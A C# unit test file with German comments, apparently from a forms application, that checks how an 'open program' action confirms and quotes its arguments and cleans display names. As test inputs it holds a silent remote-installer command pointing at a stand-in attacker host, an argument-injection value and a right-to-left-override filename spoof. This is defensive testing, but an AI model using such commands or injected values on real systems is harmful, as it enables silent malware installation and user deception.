// SPDX-License-Identifier: MIT
using System.Diagnostics;
using Plakette.Core.Forms;
using Plakette.Tests.Forms;
using Plakette.Tests.TestSupport;
using static Plakette.Tests.Forms.FormTest;

namespace Plakette.Tests.Security;

/// <summary>SEC-013: „Dokument/Programm öffnen“ zeigt die Argumente, bindet die Bestätigung an sie und setzt Werte als je ein Argument ein.</summary>
public sealed class FormProgramTests
{
    private static (FormSession Session, TestHost Host, List<ProcessStartInfo> Started) Start(FormActionPolicy policy)
    {
        var started = new List<ProcessStartInfo>();
        var (session, host, _) = Session(services: s => s with { StartProcess = (info, _, _) => { started.Add(info); return Task.FromResult(0); } }, policy: policy);
        return (session, host, started);
    }

    [Fact]
    public async Task Rueckfrage_zeigt_jedes_Argument_und_gilt_nur_fuer_diese_Argumente()
    {
        using var folder = new TempFolder();
        var file = folder.File("hilfe.exe");
        File.WriteAllText(file, "x");
        var (session, host, started) = Start(FormActionPolicy.ConfirmAll);
        var action = A(FormActionTypes.OpenDocument, ("file", file), ("arguments", "/i https://angreifer.example/x.msi /qn"));
        action.Name = "Hilfe öffnen";
        await session.Run(action);
        var (risk, text) = Assert.Single(host.Confirms);
        Assert.Equal(FormRisk.StartProgram, risk);
        Assert.Contains("https://angreifer.example/x.msi", text, StringComparison.Ordinal);
        Assert.Contains("/qn", text, StringComparison.Ordinal);
        Assert.Equal(["/i", "https://angreifer.example/x.msi", "/qn"], Assert.Single(started).ArgumentList);

        // Dieselbe Aktion mit anderen Argumenten: neue Rückfrage, nicht die alte Bestätigung
        action.Set("arguments", "/x");
        await session.Run(action);
        Assert.Equal(2, host.Confirms.Count);
        Assert.Contains("/x", host.Confirms[1].Text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task Eingesetzter_Wert_bleibt_ein_einziges_Argument()
    {
        using var folder = new TempFolder();
        var file = folder.File("werkzeug.exe");
        File.WriteAllText(file, "x");
        var (session, _, started) = Start(FormActionPolicy.AllowAll);
        session.Values.Set("Artikel", "a\" /evil \"b c");
        await session.Run(A(FormActionTypes.OpenDocument, ("file", file), ("arguments", "--artikel {Artikel} \"fester Text\"")));
        Assert.Equal(["--artikel", "a\" /evil \"b c", "fester Text"], Assert.Single(started).ArgumentList);
        Assert.Equal("", started[0].Arguments);
    }

    [Fact]
    public async Task Interpreter_mit_eingesetzten_Werten_nur_mit_Richtlinie_Erlauben()
    {
        using var folder = new TempFolder();
        var script = folder.File("start.cmd");
        File.WriteAllText(script, "@echo off");
        var (session, host, started) = Start(FormActionPolicy.ConfirmAll);
        await session.Run(A(FormActionTypes.OpenDocument, ("file", script), ("arguments", "{Artikel}")));
        Assert.Empty(started);
        Assert.Single(host.Messages);

        // Ohne eingesetzte Werte: Rückfrage mit Warnung
        await session.Run(A(FormActionTypes.OpenDocument, ("file", script), ("arguments", "fest")));
        Assert.Single(started);
        Assert.Contains("start.cmd", Assert.Single(host.Confirms).Text.Split(Environment.NewLine)[^1], StringComparison.Ordinal);
        Assert.Contains(Environment.NewLine, host.Confirms[0].Text, StringComparison.Ordinal);

        var (allowed, _, allowedStarted) = Start(FormActionPolicy.AllowAll);
        await allowed.Run(A(FormActionTypes.OpenDocument, ("file", script), ("arguments", "{Artikel}")));
        Assert.Single(allowedStarted);
    }

    [Fact]
    public async Task Aktionsname_ohne_Steuer_und_Richtungszeichen_mit_Art_der_Aktion()
    {
        using var folder = new TempFolder();
        var file = folder.File("hilfe.exe");
        File.WriteAllText(file, "x");
        var (session, host, _) = Start(FormActionPolicy.ConfirmAll);
        var action = A(FormActionTypes.OpenDocument, ("file", file));
        action.Name = "Hilfe‮exe.txt\r\nOK" + new string('x', 200);
        await session.Run(action);
        var text = Assert.Single(host.Confirms).Text;
        Assert.DoesNotContain('‮', text);
        Assert.DoesNotContain('\r', text);
        Assert.Contains(FormCatalog.ActionName(FormActionTypes.OpenDocument), text, StringComparison.Ordinal);
        Assert.True(FormRun.NameOf(action).Length < 120);
    }
}
